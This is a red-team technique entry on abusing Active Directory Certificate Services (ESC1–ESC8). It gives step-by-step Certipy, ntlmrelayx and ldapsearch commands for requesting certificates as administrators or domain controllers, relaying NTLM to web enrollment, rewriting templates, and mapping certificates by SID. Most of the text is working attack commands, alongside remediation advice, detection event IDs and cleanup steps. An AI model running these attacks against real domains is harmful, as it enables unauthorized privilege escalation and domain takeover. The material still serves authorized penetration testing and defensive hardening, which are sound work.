---
title: "ADCS Attacks — ESC1 through ESC8"
slug: adcs-esc1-esc8
category: techniques
updated: "2026-11-18"
summary: "AD CS certificate abuse ESC1-ESC8 with exact Certipy commands; ESC1 (enrollee SAN) and ESC8 (NTLM relay to web enrollment) are the most common field wins; plus identity-scoped enrollment rights (re-audit per credential), SID-only cert mapping for accounts with no UPN, certipy-ad v5 flag drift, and how to read a '0 CAs / 0 templates' negative"
tags: [active-directory, privilege-escalation, credential-access, kerberos, red-team, ldap]
sensitive: false
source_corpus_id: 0
---

# ADCS Attacks — ESC1 through ESC8

## When to use
Target runs an AD Certificate Authority. Enumerate first; Certipy names each finding by ESC number. ESC1 and ESC8 are hit most in the field.

Prereq: valid domain credential (any user), DC reachable, CA host for `-target` (name or IP; FQDN is mandatory only with Kerberos `-k`).

## Key facts / commands

### Enumerate all vulnerable templates/CA configs
```bash
certipy find -u USER@DOMAIN.LOCAL -p 'PASS' -dc-ip DC_IP -vulnerable -stdout
# Save full output for report
certipy find -u USER@DOMAIN.LOCAL -p 'PASS' -dc-ip DC_IP -vulnerable -old-bloodhound
```

### Generic exploitation pattern
```bash
# 1. Request cert (attack-specific flags below)
certipy req -u USER@DOMAIN.LOCAL -p 'PASS' -dc-ip DC_IP \
  -target ca.DOMAIN.LOCAL -ca CORP-CA -template VULNTEMPLATE [flags]
# 2. Authenticate → get NT hash + TGT
certipy auth -pfx administrator.pfx -domain DOMAIN.LOCAL
# If SID mismatch error: add -sid <TARGET-SID>
```

---

### ESC1 — Enrollee-supplied SAN (MOST COMMON)
Template has auth EKU + `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`. Requester chooses UPN → impersonate any user.
```bash
certipy req -u USER@DOMAIN.LOCAL -p 'PASS' -dc-ip DC_IP \
  -target ca.DOMAIN.LOCAL -ca CORP-CA -template VulnUserTemplate \
  -upn administrator@DOMAIN.LOCAL
certipy auth -pfx administrator.pfx -domain DOMAIN.LOCAL
```
Remediation: remove `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` from auth-EKU templates; require CA manager approval.

---

### ESC2 — Any Purpose / no EKU template
Low-priv enrollment + Any Purpose EKU (or no EKU). Cert usable for client auth.
```bash
certipy req -u USER@DOMAIN.LOCAL -p 'PASS' -ca CORP-CA -template AnyPurposeTemplate
```
Remediation: define explicit minimal EKUs; never leave Any Purpose on enrollable templates.

---

### ESC3 — Enrollment Agent certificate
Template grants Certificate Request Agent EKU. Enroll as agent, then request on behalf of admin.
```bash
certipy req -u USER@DOMAIN.LOCAL -p 'PASS' -ca CORP-CA -template EnrollAgentTemplate
certipy req -u USER@DOMAIN.LOCAL -p 'PASS' -ca CORP-CA -template User \
  -on-behalf-of 'NETBIOS\administrator' -pfx enrollment_agent.pfx   # NETBIOS = short domain name, not the FQDN
```
Remediation: restrict enrollment-agent template access; use enrollment-agent restrictions on CA.

---

### ESC4 — Writable template ACL
You have GenericWrite/WriteDACL/Owner over the template object. Rewrite to ESC1, exploit, restore.
```bash
# certipy v5: flip to ESC1-vulnerable; the original config is saved to VulnTemplate.json automatically
certipy template -u USER@DOMAIN.LOCAL -p 'PASS' -template VulnTemplate \
  -write-default-configuration -dc-ip DC_IP
# Exploit as ESC1, then restore (-no-save so the good backup is not overwritten):
certipy template -u USER@DOMAIN.LOCAL -p 'PASS' -template VulnTemplate \
  -write-configuration VulnTemplate.json -no-save -dc-ip DC_IP
# certipy v4 equivalents: -save-old (flip) / -configuration VulnTemplate.json (restore)
```
Remediation: remove write ACEs on template objects for non-Tier-0 principals.

---

### ESC5 — PKI object ACL / CA object control
Control over PKI-related AD objects (CA computer, config-partition container). Enumerate via ACL discipline same as ESC4. Certipy flags it in `find` output.

Remediation: audit ACLs on entire `CN=Public Key Services` configuration container.

---

### ESC6 — EDITF_ATTRIBUTESUBJECTALTNAME2 on CA
CA flag lets any requester specify arbitrary SAN regardless of template. Since May 2022 it is only exploitable **combined with ESC9 or ESC16** (cert issued without the SID security extension) or DCs without strong mapping; always pass `-sid` (certipy puts it in the SAN as a URL, which the KDC uses under Full Enforcement).
```bash
certipy req -u USER@DOMAIN.LOCAL -p 'PASS' -ca CORP-CA \
  -template User -upn administrator@DOMAIN.LOCAL -sid S-1-5-21-…-500
```
Remediation:
```bash
certutil -config "CA\CORP-CA" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
# then restart certsvc
```
Note: May 2022 hardening blunts SAN-only spoofing on patched DCs but it remains a finding.

---

### ESC7 — ManageCA / ManageCertificates right on CA
Allows flipping CA settings (e.g. enable ESC6) or approving pending requests.
```bash
certipy ca -u USER@DOMAIN.LOCAL -p 'PASS' -ca CORP-CA -add-officer USER
certipy ca -u USER@DOMAIN.LOCAL -p 'PASS' -ca CORP-CA -enable-template SubCA
```
Remediation: restrict ManageCA/ManageCertificates to Tier-0 CA admins only.

---

### ESC8 — NTLM relay to CA web enrollment (MOST COMMON)
CA exposes `/certsrv/` HTTP enrollment without EPA. Coerce privileged machine account → relay → cert as that machine.
```bash
# 1. Find web enrollment endpoint
certipy find -u USER@DOMAIN.LOCAL -p 'PASS' -dc-ip DC_IP -stdout | grep -i "Web Enrollment"

# 2. Start relay (before coercion)
ntlmrelayx.py -t http://ca.DOMAIN.LOCAL/certsrv/certfnsh.asp -smb2support \
  --adcs --template DomainController

# 3. Coerce a DC (PetitPotam/Coercer — see coercion-ntlm-relay entry)

# 4. Auth with issued cert
certipy auth -pfx dc01.pfx -domain DOMAIN.LOCAL
```
Remediation: enable EPA + require HTTPS on web enrollment; disable HTTP; disable web enrollment if unused.

---

### Enrollment rights are IDENTITY-SCOPED — re-audit with every credential
Enrollment rights are an ACL on the template object. The same template is "not enrollable" for
you at 10:00 and ESC1 at 11:00 because you gained a group. Certipy's verdicts are computed for
the principal that ran the scan, so a template recorded as "not applicable to our identity" is
only true **for that caller**.
```bash
# Re-scan AS the new principal (over a mirrored DC when 389 is filtered — see dc-service-mirror-over-ssh)
certipy-ad find -u 'NEWUSER@DOMAIN.LOCAL' -p 'PASS' -dc-ip 127.0.0.1 -ldap-scheme ldap -vulnerable -stdout
# Decisive fields in the template block:
#   "User Enrollable Principals" / "Enrollment Rights"  <- nested group membership expands here
#   "Certificate Name Flag: ENROLLEE_SUPPLIES_SUBJECT" + "Client Authentication: True" -> ESC1
#   "Enrollment Agent: True" / "Any Purpose: True"                                     -> ESC3 / ESC2
```
- **Re-run the rights-bearing audits (ADCS templates, AD ACLs, GPO/delegation) on every new
  credential** — not just credential reuse against services. In one engagement the winning ESC1
  template had been written down *twice* as "not applicable": nothing about the template changed,
  only the identity did, and the re-scan that revealed it took 40 seconds.
- **Group names lie.** `t0_admins` / `tier0`-style groups are frequently decoys. Weigh a group by
  `memberOf` **on the group itself** (is it nested into anything privileged?) plus one real access
  probe (C$ tree connect, DCSync attempt) — membership in a scary-named group proves nothing.

### SID-only mapping — target account has no userPrincipalName
PKINIT does not require a UPN: Windows also maps certificates by **object SID**. An account with
no `userPrincipalName` at all (common for built-in/renamed local-admin-equivalent accounts, e.g.
`_admin`) simply cannot be reached by `-upn`; issue with the SID in the SAN and name the principal
at authentication time:
```bash
# 1. Read the target's objectSid (LDIF gives a base64 BIT STRING)
ldapsearch -H ldap://<DC> -x -D '<USER>@<domain>' -w '<PASS>' -b 'DC=<dc>,DC=<tld>' \
  '(sAMAccountName=_admin)' objectSid

# 2. Decode it — identifier authority is 6 BYTES, not 8
python3 - <<'PY'
import base64
raw = base64.b64decode('BASE64_FROM_LDIF')       # revision|nsub|authority(6)|subauths(4*n LE)
n = raw[1]; auth = int.from_bytes(raw[2:8], 'big')
subs = [int.from_bytes(raw[8+4*i:12+4*i], 'little') for i in range(n)]
print('S-1-%d-%s' % (auth, '-'.join(map(str, subs))))
PY

# 3. Issue with SID (no -upn), then authenticate by explicit principal
certipy-ad req  -u 'ENROLLER@DOMAIN.LOCAL' -p 'PASS' -dc-ip <DC_IP> \
  -ca CORP-CA -template VulnUserTemplate -sid 'S-1-5-21-…-<RID>' -key-size 4096
certipy-ad auth -pfx _admin.pfx -username '_admin' -domain DOMAIN.LOCAL
```
- Wrong authority width (8 instead of 6 bytes) yields a garbage `S-1-333056-…` that the KDC
  rejects — always sanity-check that the result starts `S-1-5-21-`.
- `certipy auth` → `Object SID mismatch between certificate and user …`: re-issue adding `-sid`.
  Some KDCs demand the SID **even when the UPN is correct**, so expect a wasted request; re-issue
  with both `-upn` and `-sid` rather than debugging the auth side.
- The template's **`Minimum RSA Key Length`** can exceed 2048 (an ESC1 template in the field
  demanded 4096): the request is refused, so add `-key-size 4096`.

### certipy-ad v5.x CLI drift (breaks older cheat-sheets)
- Pass identity as `-u 'user@DOMAIN.LOCAL'`. The `DOMAIN/user` + NTLM form can fail with
  `invalidCredentials (52e)` on a **valid** password because of domain inference — discriminate
  with an independent control (`ldapwhoami -x -D 'user@DOMAIN.LOCAL' -w 'PASS'`) before believing
  the credential is bad.
- `auth` has **no** `-domain`/`-output`/`-save`: it takes `-pfx`, `-username`, `-dc-ip`, and prints
  the NT hash + saves `<upn>.ccache` by default (`-no-save`, `-print`, `-kirbi` to control output).
  Only `find`/`req` take `-output`. `-ldap-scheme`/`-ldap-port` exist for mirrored/tunneled LDAP.
- `req` names the written PFX after the **SAN UPN**, ignoring `-pfx` — expect `<upn>.pfx`.
- LDAP is only reachable over the DC's own loopback in many lab/hardened builds; tunnel it rather
  than concluding ADCS is dead — see `dc-service-mirror-over-ssh`.

---

## Detection (Event IDs)
- **4886** — CA received a certificate request
- **4887** — Certificate issued (watch anomalous SAN/UPN or machine account with auth cert)
- **4768** — TGT via PKINIT immediately after issuance from unexpected principal
- **5136** — Template/PKI object written (ESC4/ESC5 write abuses)
- **4624/4662** — Relay and account-manipulation steps (ESC8/ESC9)

## Gotchas
- `-target` accepts a name or an IP; with Kerberos (`-k`) it must be the CA's **FQDN** — SPN mismatch causes silent failure.
- `certipy auth` errors with "object SID mismatch" on some DCs — add `-sid <TARGET-SID>`; accounts
  with **no UPN** need SID-only mapping (see *SID-only mapping* above).
- A template marked "not enrollable / not applicable" is a statement about **the identity that
  scanned it**. Re-run `find -vulnerable` after every privilege gain (see above).
- `certipy-ad find` rejects `-t` as **ambiguous** (`-text/-target-ip/-target/-timeout`) — always spell
  `-timeout 10`. A run that prints `Found 0 certificate templates` / `Could not find any CAs` is a
  valid *negative* result (no ADCS deployed): it rules out ESC1–ESC8, so stop the ADCS path instead
  of re-running the same enum with different flags.
- ESC6 alone is dead on patched DCs (KB5014754 May 2022): the cert carries the requester's SID in the security extension. It revives only with ESC9/ESC16 (no SID extension) plus `-upn` **and** `-sid`. Otherwise it is a reporting finding, not a path.
- ESC8 template must match the relayed account: `DomainController` for a DC, `Machine` for member hosts (a DC cannot enroll `Machine`).
- For ESC4: always restore the original template config (v5: `-write-configuration VulnTemplate.json -no-save`; v4: `-configuration VulnTemplate.json`) — document the rollback command before exploiting.

## Cleanup / rollback
- ESC4: restore template with `certipy template ... -write-configuration VulnTemplate.json -no-save` (v5 saves the JSON automatically; v4: `-configuration`, saved via `-save-old`).
- GenericWrite on template: revert DACL using `dacledit.py -action restore` or re-grant original ACEs.
- Revoke test-issued certificates on the CA after the engagement (CA management console or `certutil -revoke`).

## References
- Source: ADScanPro/Claude-AD (GitHub)
- https://www.thehacker.recipes/ad/movement/adcs/
- https://www.thehacker.recipes/ad/movement/adcs/certificate-templates
- https://www.thehacker.recipes/ad/movement/adcs/web-endpoints
- Relacionado: `adcs-esc9-esc17`, `coercion-ntlm-relay`, `ad-acl-abuse`, `ad-opsec-telemetry`, [[kerberos-delegation-abuse]], `dc-service-mirror-over-ssh`, `kerberos-tickets-from-sessions`
